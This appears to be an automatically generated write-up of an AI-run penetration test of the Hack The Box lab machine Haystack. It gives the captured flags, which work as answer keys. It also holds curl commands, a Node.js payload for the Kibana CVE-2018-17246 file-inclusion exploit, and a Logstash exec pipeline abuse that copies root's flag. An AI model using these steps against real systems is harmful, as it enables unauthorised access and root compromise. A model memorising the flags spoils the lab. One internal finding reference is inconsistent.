# Haystack (HTB machine 195)

- **Difficulty** 48 (Easy), Linux
- **Started** 2026-11-27T14:09:07Z, IP `10.129.227.120`
- **ArTeX task** 140
- **User flag** `425be77f2f5261416da970215f505ea4` — accepted
- **Root flag** `dbe8e13bd68c5ac9ab0fcc12acc38785` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 107 blobs referencing `10.129.227.120`.
- ArTeX task `140`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated Elasticsearch leaks SSH credentials (base64) in quotes index (finding #283, `sensitive-data-exposure`)
  - **high** — Kibana 6.4.2 CVE-2018-17246 LFI-to-RCE via console apis parameter (finding #284, `rce`)
  - **critical** — Logstash (running as root) command execution via /opt/kibana/logstash_* pipeline (finding #285, `rce`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.227.120 — Elasticsearch HTTP API (9200/tcp, listening on 0.0.0.0), Elasticsearch 6.4.2 (rpm build, build_hash 04711c2, node iQEYHgS, cluster elasticsearch, xpack.installed: true but security not enforced). (finding #283)
- Index / documents: quotes (253 docs, 5 primaries / 1 replica), documents _id 166 and 197 (as enumerated in the client-side dump); also .kibana (config:6.4.2) and bank (1000 docs) readable. (finding #283)
- Interfaces: GET /, GET /_cat/indices?v, GET /_nodes, GET /quotes/_mapping, GET /quotes/_search?size=300 — all unauthenticated. (finding #283)
- Derived credential: security : <password omitted> on 22/tcp (SSH). This is the credential that is exposed; it is single-use in the sense that any holder can log in. (finding #283)
- Asset: 10.129.227.120 (host haystack), Kibana 6.4.2, server.host: "127.0.0.1", server.port: 5601. (finding #284)
- Interface: GET | POST /api/console/api_server (Console plugin), parameters sense_version and apis. (finding #284)
- Code: /usr/share/kibana/src/core_plugins/console/index.js → server.resolveApi(version, apis.split(','), reply); resolution in console/api_server/server joins the value with the plugin root and require()s it. (finding #284)
- Product scope: Kibana < 6.4.3 and < 5.6.13 (CVE-2018-17246). Any deployment where an untrusted party can reach :5601, or where a low-privileged local user exists, is exposed. (finding #284)
- Host 10.129.227.120 (haystack, CentOS 7.6.1810), Logstash 6.4.2, PID 6354 running as root with --path.settings /etc/logstash. (finding #285)
- Pipeline config: /etc/logstash/conf.d/{input,filter,output}.conf (input.conf, filter.conf, output.conf, all root:<redacted>). (finding #285)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #283 (high, `sensitive-data-exposure`) — Unauthenticated Elasticsearch leaks SSH credentials (base64) in quotes index**
- **Attack path:** Elasticsearch 6.4.2 on 10.129.227.120:9200 answers the HTTP API with no authentication at all, and its quotes index (253 documents) contains two documents whose text embeds base64-encoded SSH credentials (user: <redacted>, pass: <redacted>). Reading the index anonymously therefore yields a working SSH login as the local user security and a copy of user.txt.
- **Reproduction / commands:** (1) Confirm the service and that no credentials are required: curl -s --noproxy '*' http://10.129.227.120:9200/ → HTTP 200 JSON with "number" : "6.4.2". (2) Enumerate indices: curl -s --noproxy '*' 'http://10.129.227.120:9200/_cat/indices?v' → lists .kibana, quotes (253), bank (1000). (3) Dump the quotes index and pull the base64 strings: curl -s --noproxy '*' 'http://10.129.227.120:9200/quotes/_search?size=300&pretty' -o quotes.json (4) Decode the two hits: echo '<token omitted>' | base64 -d → pass: <redacted> echo '<redacted>' | base64 -d → user: <redacted> (trailing space)

**Finding #284 (high, `rce`) — Kibana 6.4.2 CVE-2018-17246 LFI-to-RCE via console apis parameter**
- **Attack path:** Kibana 6.4.2 (haystack, listening on 127.0.0.1:5601) exposes the Console plugin route /api/console/api_server. The apis query parameter is concatenated onto the plugin's server directory with path.join() and passed straight to Node's require(), with no path validation. By supplying a relative-traversal value pointing at an attacker-controlled .js file, an attacker with local access to the loopback interface gets arbitrary code execution as the kibana service account (uid=994). This is CVE-2018-17246.
- **Reproduction / commands:** (1) Confirm the version and that the console route is live: curl -s http://127.0.0.1:5601/api/status → "version":{"number":"6.4.2","build_hash":"<hex omitted>",...} (2) Create a Node module at a path outside the Kibana tree (must be .js; the sink is require()): cat > /tmp/kibana.js <<'JS' var c = require('child_process'); var fs = require('fs'); try { c.execSync("id > /tmp/kib_id 2>&1;" + "cat /etc/logstash/conf.d/*.conf > … (3) Send the traversal payload (relative ../ chain — an absolute /tmp/kibana.js does not work because the value is joined onto the plugin directory): curl -s -m 12 -w 'code=%{http_code}\n' \ … (4) Verify execution: cat /tmp/kib_id # uid=994(kibana) gid=992(kibana) ...

**Finding #285 (critical, `rce`) — Logstash (running as root) command execution via /opt/kibana/logstash_* pipeline**
- **Attack path:** The Logstash instance on 10.129.227.120 runs as root and is configured with a pipeline whose file input watches the glob /opt/kibana/logstash_*, extracts everything after Ejecutar comando : with a grok filter, and passes it to the exec output as "%{comando} &". The directory /opt/kibana is owned by the unprivileged kibana service account — the same account that is reachable through the Kibana 6.4.2 LFI-RCE (CVE-2018-17246, finding #1805). Any file dropped into that directory by kibana is therefore executed as root within one file-watch discovery cycle.
- **Reproduction / commands:** (1) Obtain access and confirm the running Logstash user (as security over SSH, or as kibana): ps aux | grep -i logstash → root 6354 ... org.logstash.Logstash --path.settings /etc/logstash ls -la /opt → drwxr-x--- 2 kibana kibana ... kibana (2) Read the pipeline (/etc/logstash/conf.d/*): (3) As kibana, write a payload file with an unused name under the glob, e.g. /opt/kibana/logstash_run2: Ejecutar comando : cp /root/root.txt /tmp/root.txt && cp /root/root.txt /tmp/root2.txt && chmod 644 /tmp/root.txt /tmp/root2.txt (4) Wait for the file input discovery cycle (stat_interval = 10 s; observed pickup < 60 s). Confirm via logstash API and log: curl -s http://127.0.0.1:9600/_node/stats/pipelines → exec plugin in/out = 1 tail -8 /var/log/logstash/logstash-plain.log → …

### Privilege escalation

- **Finding #285 (critical) — Logstash (running as root) command execution via /opt/kibana/logstash_* pipeline:** The Logstash instance on 10.129.227.120 runs as root and is configured with a pipeline whose file input watches the glob /opt/kibana/logstash_*, extracts everything after Ejecutar comando : with a grok filter, and passes it to the exec output as "%{comando} &". The directory /opt/kibana is owned by the unprivileged kibana service account — the same account that is reachable through the Kibana 6.4.2 LFI-RCE (CVE-2018-17246, finding #1805). Any file dropped into that directory …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 195).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=140` has status `done`, completed `2026-11-27T14:29:57.217169+00:00`.
- Findings recorded for this task: 3 (finding IDs #283, #284, #285).
- Measured impact recorded in finding reports: #283: Reachability: 1 of 1 probed Elasticsearch endpoints (/, /_cat/indices, /_nodes, /_mapping, /quotes/_search) answered 200 without any credentials; GET / returned the version banner "number": "6.4.2" and cluster name elasticsearch. Data exposure: quotes index = 253 documents, of … | #284: 3 .js payloads delivered, 2 executed. Both relative-traversal payloads ran (/tmp/kibana.js and /tmp/kibana2.js), producing uid=994(kibana) gid=992(kibana) output and writing /opt/kibana/logstash_pwn. The absolute-path variant apis=/tmp/x.js produced no output, confirming …

### Source references

- Queue entry: `notes/queue.json` (id 195, slug `haystack-195`, state `solved`, retired `true`).
- Task record: `data/tasks/140/` (5 files; task name `HTB Haystack (10.129.227.120)`).
- Local ARTEX task DB findings: #283, #284, #285.
- Captured transcripts: `data/transcripts/conv-284.jsonl`, `data/transcripts/conv-285.jsonl`, `data/transcripts/conv-286.jsonl`, `data/transcripts/exp140-planner.jsonl`, `data/transcripts/exp140-worker-i1800.jsonl`, `data/transcripts/exp140-worker-i1807.jsonl`, `data/transcripts/exp140-worker-i1809.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 107 blobs referencing `10.129.227.120`.
- Historical ARTEX run log: `.work/logs/box-195.log` (main checkout).
